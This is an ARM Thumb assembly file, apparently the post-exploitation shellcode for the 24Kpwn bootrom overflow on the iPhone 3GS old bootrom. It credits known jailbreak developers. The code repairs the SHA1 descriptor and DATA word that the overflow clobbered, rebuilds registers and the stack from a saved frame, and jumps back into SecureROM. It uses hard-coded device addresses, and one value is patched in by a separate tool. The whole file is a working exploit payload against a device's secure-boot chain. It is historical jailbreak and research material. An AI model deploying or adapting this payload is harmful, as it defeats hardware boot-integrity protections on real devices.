@ 24Kpwn shellcode for S5L8920 (iPhone 3GS) old bootrom, iBoot-359.3.
@ Restores the first DATA word and resumes in SecureROM.
@ Credit: 24Kpwn (0x24000 segment overflow) by chronic, CPICH, ius,
@ MuscleNerd, Planetbeing, pod2g, posixninja, et al.

.text
.code 16
.thumb_func
.global _start
_start:
    ldr  r0, sha1_dword_address
    ldr  r1, sha1_dword_value
    str  r1, [r0]                    @ repair the SHA1 descriptor the overflow hit
    ldr  r0, data_address
    ldr  r1, data_word
    str  r1, [r0]                    @ restore the first DATA word
    ldr  r0, frame
    mov  sp, r0
    pop  {r2-r4}
    mov  r8, r2
    mov  r10, r3
    mov  r11, r4
    pop  {r4-r7}
    pop  {r0}
    ldr  r0, status_address
    movs r1, #0
    str  r1, [r0]
    ldr  r0, resume
    bx   r0                          @ back into SecureROM
.p2align 2, 0
sha1_dword_address: .word 0x840241cc
sha1_dword_value:   .word 0x80100040
data_address:       .word 0x84000040
data_word:          .word 0          @ filled in by reimagine
status_address:     .word 0x84033f30
frame:              .word 0x84033efc
resume:             .word 0x2673
